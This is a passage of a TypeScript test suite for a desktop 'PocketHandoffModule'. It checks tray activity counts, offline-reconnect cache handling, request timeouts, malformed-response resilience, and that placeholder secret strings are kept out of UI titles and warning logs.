                kind: "direct",
                name: "Direct",
                direct_peer: { kind: "agent", display_name: "Linger" },
              },
              {
                id: "room-uncovered",
                kind: "room",
                name: "Architecture Review",
              },
            ],
          });
        }
        if (url.includes("/background-tasks")) {
          if (url.includes("/rooms/room-1/background-tasks")) {
            return jsonResponse({
              items: [{ id: "task-old", status: "running" }],
            });
          }
          if (url.includes("/rooms/room-fresh/background-tasks")) {
            return jsonResponse({
              items: [{ id: "task-fresh", status: "running" }],
            });
          }
          return jsonResponse({ items: [] });
        }
        return jsonResponse({});
      },
    });
    await f.module.refreshNow();

    const tray = f.module.snapshot().trayActivity;
    // needsYouCount = 1 decision + 1 deduplicated blocked terminal + 1 unsnoozed tracking + 1 failed room = 4
    // (waiting_work_items is kept separate in waitingWorkItemsCount!)
    expect(tray.needsYouCount).toBe(4);
    expect(tray.waitingWorkItemsCount).toBe(1);
    // runningCount = max(2 tasks + 1 uncovered room, 1 local daemon) + 1 herdr working = 4
    expect(tray.runningCount).toBe(4);
    expect(tray.anotherMeName).toBe("Linger");
    expect(tray.herdrAvailable).toBe(true);
    expect(tray.terminals).toHaveLength(2);
    expect(tray.terminals[0]).toMatchObject({
      address: "t-blocked",
      status: "blocked",
      computerId: COMPUTER,
    });
    expect(tray.needsYouItems.map((i) => i.kind)).toEqual([
      "decision",
      "terminal",
      "tracking",
      "failed_room",
    ]);
    // Secret token must be stripped from decision preview title.
    expect(tray.needsYouItems[0]?.title).not.toContain("sk-1234567890abcdef");
    expect(tray.runningItems.map((i) => i.kind)).toEqual([
      "task",
      "task",
      "room",
      "terminal",
    ]);
    expect(tray.runningItems[2]).toMatchObject({
      kind: "room",
      title: "Architecture Review",
      roomId: "room-uncovered",
    });
    expect(tray.networkPrivacy).toEqual({
      available: true,
      localOnly: false,
      pendingApprovals: 1,
      offDeviceBytes: 1_700,
    });

    // refreshIfStale skips within threshold and refreshes once stale.
    const syncAt = f.module.snapshot().lastInboxSyncAt!;
    now += 1_500;
    await f.module.refreshIfStale(3_000);
    expect(f.module.snapshot().lastInboxSyncAt).toBe(syncAt);
    now += 2_000;
    await f.module.refreshIfStale(3_000);
    expect(f.module.snapshot().lastInboxSyncAt).toBe(now);

    await f.host.stop("quit");
  });

  it("P2-B: clears remote activity cache on offline transition, invalidates in-flight pre-offline responses, and does not resurrect stale tasks on quick reconnect", async () => {
    let now = 1_700_000_000_000;
    let roomActivityCall = 0;
    let resolveInFlight!: (res: Response) => void;
    let resolveFresh!: (res: Response) => void;

    const f = await createFixture({
      now: () => now,
      fetcher: async (input) => {
        const url =
          typeof input === "string"
            ? input
            : input instanceof URL
              ? input.href
              : input.url;
        if (url.includes("/inbox/needs-you")) {
          return jsonResponse(emptyInbox());
        }
        if (url.includes("/room-activity")) {
          roomActivityCall += 1;
          if (roomActivityCall === 1) {
            return jsonResponse({
              running_room_ids: ["room-1"],
              running_tasks: [
                {
                  task_id: "task-old",
                  title: "Old running task",
                  origin_room_id: "room-1",
                  status: "running",
                },
              ],
              failed_rooms: [],
            });
          }
          if (roomActivityCall === 2) {
            return await new Promise<Response>((resolve) => {
              resolveInFlight = resolve;
            });
          }
          return await new Promise<Response>((resolve) => {
            resolveFresh = resolve;
          });
        }
        if (url.includes("/background-tasks")) {
          if (url.includes("/rooms/room-1/background-tasks")) {
            return jsonResponse({
              items: [{ id: "task-old", status: "running" }],
            });
          }
          if (url.includes("/rooms/room-fresh/background-tasks")) {
            return jsonResponse({
              items: [{ id: "task-fresh", status: "running" }],
            });
          }
          return jsonResponse({ items: [] });
        }
        return jsonResponse({});
      },
    });

    // 1. Initial online poll caches task-old.
    await vi.waitFor(() => {
      expect(f.module.powerAwakeActivity().remoteActiveRunIds).toEqual([
        "task:task-old",
      ]);
    });
    expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBe(now);

    // 2. Start a second poll that stays in-flight while status drops offline.
    now += 1_000;
    const inFlightPromise = f.module.refreshNow();
    await vi.waitFor(() => {
      expect(roomActivityCall).toBe(2);
    });

    // 3. Offline status callback immediately clears cached remote runs & invalidates in-flight epoch.
    f.setStatus({ tone: "offline", label: "Offline", running: 0 });
    expect(f.module.powerAwakeActivity().remoteActiveRunIds).toEqual([]);
    expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBeUndefined();

    // 4. Reconnect 20ms later (before any new fetch resolves): old cache MUST NOT resurrect!
    now += 20;
    f.setStatus({ tone: "online", label: "Online", running: 0 });
    await vi.waitFor(() => {
      expect(roomActivityCall).toBe(3);
    });
    expect(f.module.powerAwakeActivity().remoteActiveRunIds).toEqual([]);
    expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBeUndefined();

    // 5. Stale pre-offline in-flight response arrives now -> MUST be discarded!
    resolveInFlight(
      jsonResponse({
        running_room_ids: ["room-stale"],
        running_tasks: [
          {
            task_id: "task-stale-inflight",
            title: "Stale pre-offline task",
            origin_room_id: "room-stale",
            status: "running",
          },
        ],
        failed_rooms: [],
      }),
    );
    await inFlightPromise;
    expect(f.module.powerAwakeActivity().remoteActiveRunIds).toEqual([]);
    expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBeUndefined();

    // 6. Fresh post-reconnect snapshot resolves -> now updates activity cleanly.
    now += 50;
    resolveFresh(
      jsonResponse({
        running_room_ids: ["room-fresh"],
        running_tasks: [
          {
            task_id: "task-fresh",
            title: "Fresh post-reconnect task",
            origin_room_id: "room-fresh",
            status: "running",
          },
        ],
        failed_rooms: [],
      }),
    );
    await vi.waitFor(() => {
      expect(f.module.powerAwakeActivity().remoteActiveRunIds).toEqual([
        "task:task-fresh",
      ]);
    });
    expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBe(now);

    await f.host.stop("quit");
  });
});

interface LoggedEvent {
  readonly level: "info" | "warn" | "error";
  readonly event: string;
  readonly fields?: Record<string, unknown>;
}

const ALLOWED_WARN_KEYS = new Set([
  "error_kind",
  "timed_out",
  "timeout_ms",
  "status",
  "consecutive_failures",
  "backoff_ms",
  "state",
]);

function makePendingDecision(id = "dec-1", roomId = "room-1") {
  return {
    decision_id: id,
    message_id: `msg-${id}`,
    room_id: roomId,
    room_name: "Ops",
    room_kind: "room",
    created_at: "2026-12-25T10:00:00Z",
    snoozed: false,
    room_member_decision_allowed: false,
    card: makeCard({ decision_id: id, kind: "runtime_permission" }),
  };
}

function makeWaitingWorkItem(id = "wi-1") {
  return {
    work_item: { id, title: "Waiting task", state: "waiting" },
    needs_approval: false,
    pending_decision_ids: [],
    snoozed: false,
  };
}

async function startLoopbackServer(
  handler: (req: IncomingMessage, res: ServerResponse) => void,
): Promise<{ readonly url: string; close(): Promise<void> }> {
  const server = createServer(handler);
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  const address = server.address();
  if (!address || typeof address === "string") {
    throw new Error("Expected TCP loopback address");
  }
  return {
    url: `http://127.0.0.1:${String(address.port)}`,
    close: () =>
      new Promise<void>((resolve) => {
        server.closeAllConnections();
        server.close(() => resolve());
      }),
  };
}

async function createReliabilityFixture(
  options: Partial<
    Omit<PocketHandoffOptions, "screenLock" | "sessionCookie">
  > & {
    readonly config?: Partial<DesktopConfig>;
    readonly status?: StatusSummary;
    readonly cookie?: string | (() => Promise<string | undefined>);
    readonly daemonSnapshot?: () => Promise<unknown[] | null>;
    readonly autoStart?: boolean;
  } = {},
) {
  let currentStatus: StatusSummary = options.status ?? {
    tone: "online",
    label: "Online · Idle",
    running: 0,
  };
  const screenLock = createFakeScreenLock();
  const bus = new EventBus();
  const logs: LoggedEvent[] = [];
  const config = new ConfigStore(path.join(tempDirectory(), "config.json"), {
    serverUrl: SERVER,
    tenantId: TENANT,
    computerId: COMPUTER,
    ownerActorId: "actor-a",
    ...options.config,
  });
  const sessionCookie = vi.fn(async () =>
    typeof options.cookie === "function"
      ? options.cookie()
      : "cookie" in options
        ? options.cookie
        : COOKIE,
  );
  const module = new PocketHandoffModule({
    screenLock: screenLock.api,
    sessionCookie,
    readHerdrActivity:
      options.readHerdrActivity ??
      (async () => ({ available: false, workingCount: 0, blockedCount: 0 })),
    ...(options.fetcher ? { fetcher: options.fetcher } : {}),
    pollIntervalMs: options.pollIntervalMs ?? 0,
    minRefreshGapMs: options.minRefreshGapMs ?? 0,
    ...(options.lockRefreshTimeoutMs !== undefined
      ? { lockRefreshTimeoutMs: options.lockRefreshTimeoutMs }
      : {}),
    ...(options.handoffTimeoutMs !== undefined
      ? { handoffTimeoutMs: options.handoffTimeoutMs }
      : {}),
    ...(options.inboxTimeoutMs !== undefined
      ? { inboxTimeoutMs: options.inboxTimeoutMs }
      : {}),
    ...(options.auxiliaryTimeoutMs !== undefined
      ? { auxiliaryTimeoutMs: options.auxiliaryTimeoutMs }
      : {}),
    ...(options.now ? { now: options.now } : {}),
    ...(options.random ? { random: options.random } : {}),
  });
  const language = new LanguageModule({ systemLanguages: () => ["en-US"] });
  const modules = [
    stubModule("Config"),
    language,
    { ...stubModule("Status"), current: () => currentStatus } as never,
    ...(options.daemonSnapshot
      ? [
          {
            ...stubModule("ComputerDaemon"),
            networkActivity: { snapshot: options.daemonSnapshot },
          } as never,
        ]
      : []),
    module,
  ];
  const host = new ModuleHost(modules, {
    config,
    bus,
    log: {
      info: (event, fields) => logs.push({ level: "info", event, fields }),
      warn: (event, fields) => logs.push({ level: "warn", event, fields }),
      error: (event, fields) => logs.push({ level: "error", event, fields }),
    },
  });
  if (options.autoStart !== false) {
    await host.start();
  }
  return {
    bus,
    config,
    host,
    logs,
    module,
    screenLock,
    sessionCookie,
    setStatus(next: StatusSummary) {
      currentStatus = next;
      bus.emit("status.changed", next);
    },
  };
}

describe("PocketHandoffModule reliability and timeout cascade fixes", () => {
  it("uses the fresh inbox at the lock deadline even if Herdr is still sampling", async () => {
    vi.useFakeTimers();
    let slow = false;
    const dispatch = vi.fn();
    const f = await createReliabilityFixture({
      minRefreshGapMs: 60_000,
      lockRefreshTimeoutMs: 100,
      readHerdrActivity: async () => {
        if (slow) await new Promise((resolve) => setTimeout(resolve, 500));
        return { available: true, workingCount: slow ? 2 : 0, blockedCount: 0 };
      },
      fetcher: async (input) => {
        const url = requestUrlText(input);
        if (url.endsWith("/inbox/needs-you"))
          return jsonResponse({ decisions: [makePendingDecision()] });
        if (url.endsWith("/handoff-state")) dispatch();
        return jsonResponse({});
      },
    });
    try {
      await f.module.refreshNow();
      slow = true;
      f.screenLock.emit("lock-screen");
      await vi.advanceTimersByTimeAsync(100);
      expect(dispatch).toHaveBeenCalledOnce();
      await vi.advanceTimersByTimeAsync(500);
      expect(dispatch).toHaveBeenCalledOnce();
      expect(f.module.snapshot().herdrWorkingCount).toBe(0);
    } finally {
      await f.host.stop("quit");
    }
  });

  it.each(["fetch", "body"])(
    "releases a stalled background-task %s and allows another refresh",
    async (stage) => {
      vi.useFakeTimers();
      let stall = false;
      const f = await createReliabilityFixture({
        inboxTimeoutMs: 100,
        config: {
          powerAwake: {
            mode: "prevent-app-suspension",
            pauseOnLowBattery: true,
          },
        },
        fetcher: async (input) => {
          const url = requestUrlText(input);
          if (url.endsWith("/room-activity"))
            return jsonResponse({
              running_tasks: [
                { task_id: "t", origin_room_id: "room", status: "running" },
              ],
            });
          if (!url.endsWith("/background-tasks")) return jsonResponse({});
          if (!stall)
            return jsonResponse({ items: [{ id: "t", status: "running" }] });
          if (stage === "fetch") return new Promise<Response>(() => {});
          const response = jsonResponse({});
          response.json = () => new Promise(() => {});
          return response;
        },
      });
      try {
        await f.module.refreshNow();
        const initial = f.module.powerAwakeActivity().remoteObservedAtMs;
        expect(initial).toBeDefined();
        stall = true;
        const settled = vi.fn();
        void f.module.refreshNow().then(settled);
        await vi.advanceTimersByTimeAsync(100);
        expect(settled).toHaveBeenCalledOnce();
        expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBe(initial);
        stall = false;
        await f.module.refreshNow();
        expect(f.module.powerAwakeActivity().remoteObservedAtMs).toBe(
          Date.now(),
        );
      } finally {
        await f.host.stop("quit");
      }
    },
  );

  it("real loopback HTTP: slow auxiliary endpoints never cascade TimeoutError onto fast core inbox and room-activity", async () => {
    const server = await startLoopbackServer((req, res) => {
      const url = req.url ?? "";
      if (url.includes("/inbox/needs-you")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            ...emptyInbox(),
            decisions: [makePendingDecision("dec-fast", "room-fast")],
          }),
        );
        return;
      }
      if (url.includes("/room-activity")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            running_room_ids: ["room-fast"],
            running_tasks: [],
            failed_rooms: [],
          }),
        );
        return;
      }
      if (
        url.includes("/v0/local/network-activity") ||
        url.includes("/local-health/summary")
      ) {
        // Stall far past auxiliaryTimeoutMs so undici would abort unread siblings if joined early.
        const timer = setTimeout(() => {
          if (!res.destroyed) {
            res.writeHead(200, { "content-type": "application/json" });
            res.end(JSON.stringify({ pending: [], events: [] }));
          }
        }, 2_000);
        res.on("close", () => clearTimeout(timer));
        return;
      }
      if (url.includes("/another-me")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ room_id: "room-am" }));
        return;
      }
      if (url.includes("/rooms")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ items: [], page: { has_more: false } }));
        return;
      }
      res.writeHead(404);
      res.end();
    });

    try {
      const started = Date.now();
      const f = await createReliabilityFixture({
        config: { serverUrl: server.url },
        inboxTimeoutMs: 2_000,
        auxiliaryTimeoutMs: 120,
        autoStart: false,
      });
      await f.host.start();
      await f.module.refreshNow();
      const elapsed = Date.now() - started;

      expect(f.module.snapshot().needsYouItems).toHaveLength(1);
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe("dec-fast");
      expect(f.module.snapshot().summary.active_count).toBe(1);
      expect(
        f.logs.filter(
          (l) =>
            l.event === "pocket_handoff.inbox_refresh_failed" ||
            l.event === "pocket_handoff.room_activity_refresh_failed",
        ),
      ).toEqual([]);
      expect(elapsed).toBeLessThan(1_000);
      await f.host.stop("quit");
    } finally {
      await server.close();
    }
  });

  it("hanging body.cancel() and non-cooperative fetcher never pin refresh flight or stop()", async () => {
    let phase: "hanging" | "cancel_hang" | "healthy" = "cancel_hang";
    const cancelCalls: number[] = [];
    const fetcher: typeof fetch = vi.fn(async (input) => {
      const url = String(input);
      if (phase === "cancel_hang") {
        // Non-OK response whose body.cancel() never settles.
        const fakeBody = {
          cancel: () => {
            cancelCalls.push(1);
            return new Promise<void>(() => {});
          },
        };
        return {
          ok: false,
          status: 503,
          bodyUsed: false,
          body: fakeBody,
          json: async () => ({}),
        } as unknown as Response;
      }
      if (phase === "hanging") {
        // Non-cooperative fetcher that ignores AbortSignal completely.
        return new Promise<Response>(() => {});
      }
      if (url.includes("/inbox/needs-you")) {
        return jsonResponse({
          ...emptyInbox(),
          decisions: [makePendingDecision("dec-recovered", "room-1")],
        });
      }
      if (url.includes("/room-activity")) return jsonResponse({});
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({
      fetcher,
      inboxTimeoutMs: 60,
      auxiliaryTimeoutMs: 40,
      autoStart: false,
    });
    await f.host.start();

    // 1. Hanging body.cancel() on 503 settles promptly without pinning.
    const t0 = Date.now();
    await f.module.refreshNow();
    expect(Date.now() - t0).toBeLessThan(400);
    expect(cancelCalls.length).toBeGreaterThan(0);

    // 2. Non-cooperative fetcher times out promptly without pinning #refreshInFlight.
    phase = "hanging";
    const t1 = Date.now();
    await f.module.refreshNow();
    expect(Date.now() - t1).toBeLessThan(400);

    // 3. Subsequent healthy refresh succeeds cleanly.
    phase = "healthy";
    await f.module.refreshNow();
    expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
      "dec-recovered",
    );

    // 4. stop() while a hanging fetch is in flight settles in < 100ms.
    phase = "hanging";
    void f.module.refreshNow();
    const stopStart = Date.now();
    await f.host.stop("quit");
    expect(Date.now() - stopStart).toBeLessThan(100);
  });

  it("sync throws, invalid JSON with secret snippet, and malformed payloads cause zero unhandled rejections, preserve prior state, commit healthy siblings, and emit only allowlisted warning fields", async () => {
    const unhandled: unknown[] = [];
    const onUnhandled = (reason: unknown) => unhandled.push(reason);
    process.on("unhandledRejection", onUnhandled);

    let mode:
      | "valid"
      | "sync_throw_inbox"
      | "invalid_json_inbox"
      | "malformed_decisions_null"
      | "malformed_decisions_empty_obj"
      | "malformed_waiting_null"
      | "malformed_waiting_empty_obj"
      | "malformed_decisions_type"
      | "malformed_room_tasks_null" = "valid";

    const fetcher: typeof fetch = vi.fn((input) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        if (mode === "sync_throw_inbox") {
          throw new Error("sync explosion SECRET_SYNC_DATA");
        }
        if (mode === "invalid_json_inbox") {
          return Promise.resolve(
            new Response("<html>SECRET_RESPONSE_BODY_LEAK</html>", {
              status: 200,
              headers: { "content-type": "application/json" },
            }),
          );
        }
        if (mode === "malformed_decisions_null") {
          return Promise.resolve(jsonResponse({ decisions: [null] }));
        }
        if (mode === "malformed_decisions_empty_obj") {
          return Promise.resolve(jsonResponse({ decisions: [{}] }));
        }
        if (mode === "malformed_waiting_null") {
          return Promise.resolve(jsonResponse({ waiting_work_items: [null] }));
        }
        if (mode === "malformed_waiting_empty_obj") {
          return Promise.resolve(jsonResponse({ waiting_work_items: [{}] }));
        }
        if (mode === "malformed_decisions_type") {
          return Promise.resolve(jsonResponse({ decisions: "not-an-array" }));
        }
        if (mode === "malformed_room_tasks_null") {
          return Promise.resolve(
            jsonResponse({
              ...emptyInbox(),
              decisions: [makePendingDecision("dec-sibling-ok", "room-1")],
            }),
          );
        }
        return Promise.resolve(
          jsonResponse({
            ...emptyInbox(),
            decisions: [makePendingDecision("dec-initial", "room-1")],
            waiting_work_items: [makeWaitingWorkItem("wi-initial")],
          }),
        );
      }
      if (url.includes("/room-activity")) {
        if (mode === "malformed_room_tasks_null") {
          return Promise.resolve(
            jsonResponse({
              running_room_ids: ["r-bad"],
              running_tasks: [null],
            }),
          );
        }
        const roomId =
          mode === "valid" ? "room-initial" : `room-sibling-${mode}`;
        return Promise.resolve(
          jsonResponse({
            running_room_ids: [roomId],
            running_tasks: [],
            failed_rooms: [],
          }),
        );
      }
      return Promise.resolve(jsonResponse({}));
    });

    try {
      const f = await createReliabilityFixture({
        fetcher,
        inboxTimeoutMs: 500,
        autoStart: false,
      });
      await f.host.start();
      await f.module.refreshNow();
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-initial",
      );
      expect(f.module.snapshot().waitingWorkItemsCount).toBe(1);
      expect(f.module.snapshot().summary.active_count).toBe(1);

      // Sync throw on inbox -> prior inbox preserved, healthy room-activity commits.
      mode = "sync_throw_inbox";
      await f.module.refreshNow();
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-initial",
      );
      expect(f.module.snapshot().trayActivity.runningItems[0]?.id).toBe(
        "room:room-sibling-sync_throw_inbox",
      );

      // Invalid JSON with secret snippet -> allowlisted warning only, prior inbox preserved.
      mode = "invalid_json_inbox";
      await f.module.refreshNow();
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-initial",
      );

      // All malformed inbox shapes -> preserve prior valid inbox, commit healthy room-activity.
      for (const badMode of [
        "malformed_decisions_null",
        "malformed_decisions_empty_obj",
        "malformed_waiting_null",
        "malformed_waiting_empty_obj",
        "malformed_decisions_type",
      ] as const) {
        mode = badMode;
        await f.module.refreshNow();
        expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
          "dec-initial",
        );
        expect(f.module.snapshot().waitingWorkItemsCount).toBe(1);
        expect(f.module.snapshot().trayActivity.runningItems[0]?.id).toBe(
          `room:room-sibling-${badMode}`,
        );
      }

      // Malformed room-activity -> preserve prior valid room-activity, commit healthy inbox sibling.
      mode = "malformed_room_tasks_null";
      await f.module.refreshNow();
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-sibling-ok",
      );
      expect(f.module.snapshot().trayActivity.runningItems[0]?.id).toBe(
        "room:room-sibling-malformed_decisions_type",
      );

      const warnings = f.logs.filter((l) => l.level === "warn");
      expect(warnings.length).toBeGreaterThanOrEqual(8);
      for (const w of warnings) {
        const keys = Object.keys(w.fields ?? {});
        for (const key of keys) {
          expect(ALLOWED_WARN_KEYS.has(key)).toBe(true);
        }
        const serialized = JSON.stringify(w.fields ?? {});
        expect(serialized).not.toContain("SECRET_RESPONSE_BODY_LEAK");
        expect(serialized).not.toContain("SECRET_SYNC_DATA");
        expect(serialized).not.toContain("SyntaxError");
      }

      await new Promise((r) => setTimeout(r, 20));
      expect(unhandled).toEqual([]);
      await f.host.stop("quit");
    } finally {
      process.off("unhandledRejection", onUnhandled);
    }
  });

  it("lock-screen refresh skips auxiliary telemetry and #fetchDropTargets respects custom inboxTimeoutMs", async () => {
    const requestedUrls: string[] = [];
    let daemonCalls = 0;
    let hangDropTargets = false;
    const fetcher: typeof fetch = vi.fn(async (input, init) => {
      const url = String(input);
      requestedUrls.push(url);
      if (hangDropTargets && url.includes("/another-me")) {
        return new Promise<Response>((_, reject) => {
          init?.signal?.addEventListener("abort", () =>
            reject(new DOMException("Aborted", "AbortError")),
          );
        });
      }
      if (url.includes("/inbox/needs-you")) {
        return jsonResponse({
          ...emptyInbox(),
          decisions: [makePendingDecision("dec-lock", "room-1")],
        });
      }
      if (url.includes("/v0/me/desktop/handoff-state")) {
        return jsonResponse({ handoff_triggered: true });
      }
      return jsonResponse({});
    });

    let now = 1_700_000_000_000;
    const f = await createReliabilityFixture({
      fetcher,
      daemonSnapshot: async () => {
        daemonCalls += 1;
        return [];
      },
      inboxTimeoutMs: 70,
      minRefreshGapMs: 1_000,
      now: () => now,
    });
    await f.module.refreshNow();

    requestedUrls.length = 0;
    daemonCalls = 0;
    now += 5_000; // Make inbox stale so lock triggers a lock-screen refresh.

    f.screenLock.emit("lock-screen");
    await vi.waitFor(() => {
      expect(
        requestedUrls.some((u) => u.includes("/v0/me/desktop/handoff-state")),
      ).toBe(true);
    });

    expect(requestedUrls.some((u) => u.includes("/inbox/needs-you"))).toBe(
      true,
    );
    expect(requestedUrls.some((u) => u.includes("/room-activity"))).toBe(true);
    expect(
      requestedUrls.some((u) => u.includes("/v0/local/network-activity")),
    ).toBe(false);
    expect(requestedUrls.some((u) => u.includes("/local-health/summary"))).toBe(
      false,
    );
    expect(requestedUrls.some((u) => u.includes("/another-me"))).toBe(false);
    expect(daemonCalls).toBe(0);

    // #fetchDropTargets respects custom inboxTimeoutMs (70ms, not 15s default).
    hangDropTargets = true;
    const start = Date.now();
    const targets = await f.module.ensureDropTargets();
    expect(targets).toEqual([]);
    expect(Date.now() - start).toBeLessThan(400);

    await f.host.stop("quit");
  });

  it("expires remote network and health telemetry past 60s without stale Local only and clears on 401/403 while keeping fresh daemon evidence", async () => {
    let now = 1_700_000_000_000;
    let netStatus = 200;
    let healthStatus = 200;
    let daemonEvents: unknown[] | null = null;

    const fetcher: typeof fetch = vi.fn(async (input) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) return jsonResponse(emptyInbox());
      if (url.includes("/room-activity")) return jsonResponse({});
      if (url.includes("/v0/local/network-activity")) {
        if (netStatus !== 200) return new Response(null, { status: netStatus });
        return jsonResponse({ pending: [], events: [] });
      }
      if (url.includes("/local-health/summary")) {
        if (healthStatus !== 200) {
          return new Response(null, { status: healthStatus });
        }
        return jsonResponse({
          highest_severity: "advisory",
          computers: [
            {
              computer_id: COMPUTER,
              supported: true,
              viewer_is_owner: true,
              status: "advisory",
              actionable_finding_count: 1,
            },
          ],
        });
      }
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({
      fetcher,
      daemonSnapshot: async () => daemonEvents,
      now: () => now,
      autoStart: false,
    });
    await f.host.start();
    await f.module.refreshNow();

    expect(f.module.snapshot().trayActivity.networkPrivacy).toEqual({
      available: true,
      localOnly: true,
      pendingApprovals: 0,
      offDeviceBytes: 0,
    });
    expect(f.module.snapshot().trayActivity.localModelCheckup?.severity).toBe(
      "advisory",
    );

    // Advance past 60s window -> stale remote telemetry clears (never claims stale "Local only").
    now += 61_000;
    expect(f.module.snapshot().trayActivity.networkPrivacy).toEqual({
      available: false,
      localOnly: false,
      pendingApprovals: 0,
      offDeviceBytes: 0,
    });
    expect(f.module.snapshot().trayActivity.localModelCheckup).toBeUndefined();

    // Refresh again cleanly, then fail auxiliary with 401/403 while local daemon reports fresh off-device traffic.
    await f.module.refreshNow();
    expect(f.module.snapshot().trayActivity.networkPrivacy.localOnly).toBe(
      true,
    );
    expect(f.module.snapshot().trayActivity.localModelCheckup?.severity).toBe(
      "advisory",
    );

    now += 2_000;
    netStatus = 401;
    healthStatus = 403;
    daemonEvents = [{ boundary: "internet", at: now, sent: 120, received: 80 }];
    await f.module.refreshNow();

    expect(f.module.snapshot().trayActivity.localModelCheckup).toBeUndefined();
    expect(f.module.snapshot().trayActivity.networkPrivacy).toEqual({
      available: true,
      localOnly: false,
      pendingApprovals: 0,
      offDeviceBytes: 200,
    });

    await f.host.stop("quit");
  });

  it("coalesces concurrent refreshes (peak = 1), queues one merged follow-up for wider scope without aborting skipTargets, and settles dirty refreshNow() after reread", async () => {
    let activeInbox = 0;
    let peakInbox = 0;
    let activeActivity = 0;
    let peakActivity = 0;
    let inboxCall = 0;
    let targetsCalls = 0;
    let abortedInboxCalls = 0;
    let releaseFirstInbox!: () => void;
    let releaseSecondInbox!: () => void;
    let releaseThirdInbox!: () => void;
    let holdDecisions = true;

    const fetcher: typeof fetch = vi.fn(async (input, init) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        inboxCall += 1;
        const callNum = inboxCall;
        activeInbox += 1;
        peakInbox = Math.max(peakInbox, activeInbox);
        try {
          if (callNum === 1) {
            init?.signal?.addEventListener("abort", () => {
              abortedInboxCalls += 1;
            });
            await new Promise<void>((r) => {
              releaseFirstInbox = r;
            });
          } else if (callNum === 2) {
            await new Promise<void>((r) => {
              releaseSecondInbox = r;
            });
          } else if (callNum === 3) {
            await new Promise<void>((r) => {
              releaseThirdInbox = r;
            });
          }
          return jsonResponse({
            ...emptyInbox(),
            decisions: holdDecisions
              ? [makePendingDecision("dec-opt", "room-1")]
              : [],
          });
        } finally {
          activeInbox -= 1;
        }
      }
      if (url.includes("/room-activity")) {
        activeActivity += 1;
        peakActivity = Math.max(peakActivity, activeActivity);
        try {
          return jsonResponse({});
        } finally {
          activeActivity -= 1;
        }
      }
      if (url.includes("/another-me")) {
        targetsCalls += 1;
        return jsonResponse({ room_id: "room-am" });
      }
      if (url.includes("/rooms")) {
        return jsonResponse({ items: [], page: { has_more: false } });
      }
      return jsonResponse({});
    });

    let now = 1_700_000_000_000;
    const f = await createReliabilityFixture({
      fetcher,
      config: {
        powerAwake: {
          mode: "prevent-app-suspension",
          pauseOnLowBattery: true,
        },
      },
      status: { tone: "offline", label: "Offline", running: 0 },
      autoStart: true,
      minRefreshGapMs: 0,
      now: () => now,
    });
    // Finish initial online flight cleanly first.
    f.setStatus({ tone: "online", label: "Online", running: 0 });
    await vi.waitFor(() => expect(inboxCall).toBe(1));
    releaseFirstInbox();
    await vi.waitFor(() => expect(targetsCalls).toBe(1));

    // Expire drop-targets TTL (> 60s), reset counters, and start a skipTargets: true flight.
    now += 61_000;
    inboxCall = 0;
    targetsCalls = 0;
    const skipTargetsFlight = f.module.refreshPowerAwakeIfLocal();
    await vi.waitFor(() => expect(inboxCall).toBe(1));

    // While skipTargets flight (flight 1) is open, fire multiple wider full-scope refreshes -> MUST NOT abort flight 1!
    const follow1 = f.module.refreshNow();
    const follow2 = f.module.refreshIfStale(0);
    const follow3 = f.module.refreshNow();
    expect(abortedInboxCalls).toBe(0);
    expect(inboxCall).toBe(1);

    // Finish flight 1 (skips targets) -> exactly ONE merged sequential follow-up (flight 2) runs and fetches targets!
    releaseFirstInbox();
    await skipTargetsFlight;
    expect(targetsCalls).toBe(0);
    await vi.waitFor(() => expect(inboxCall).toBe(2));
    expect(abortedInboxCalls).toBe(0);

    // While flight 2 is in flight, optimistically remove decision and call refreshNow() -> queues dirty reread (flight 3) and settles only AFTER flight 3!
    f.module.removeDecisionOptimistically("dec-opt");
    holdDecisions = false;
    let dirtySettled = false;
    const dirtyRefresh = f.module.refreshNow().then(() => {
      dirtySettled = true;
    });

    releaseSecondInbox();
    await Promise.all([follow1, follow2, follow3]);
    await vi.waitFor(() => expect(inboxCall).toBe(3));
    expect(dirtySettled).toBe(false);

    releaseThirdInbox();
    await dirtyRefresh;
    expect(dirtySettled).toBe(true);
    expect(f.module.snapshot().needsYouItems).toEqual([]);
    expect(peakInbox).toBe(1);
    expect(peakActivity).toBe(1);
    expect(targetsCalls).toBe(1);

    await f.host.stop("quit");
  });

  it("applies bounded exponential backoff with jitter on transient failures and resets on recovery, reconnect, server change, and refreshNow()", async () => {
    let now = 1_700_000_000_000;
    let randValue = 1;
    let failStatus = 503;
    let inboxCalls = 0;
    const fetcher: typeof fetch = vi.fn(async (input) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        inboxCalls += 1;
        return failStatus === 200
          ? jsonResponse(emptyInbox())
          : new Response(null, { status: failStatus });
      }
      if (url.includes("/room-activity")) {
        return failStatus === 200
          ? jsonResponse({})
          : new Response(null, { status: failStatus });
      }
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({
      fetcher,
      now: () => now,
      random: () => randValue,
      minRefreshGapMs: 0,
      autoStart: false,
    });
    await f.host.start();
    await vi.waitFor(() => expect(inboxCalls).toBe(1));

    // Drive 6 consecutive transient failures (without calling refreshNow() which resets backoff).
    const expectedBackoffs = [10_000, 20_000, 40_000, 80_000, 120_000, 120_000];
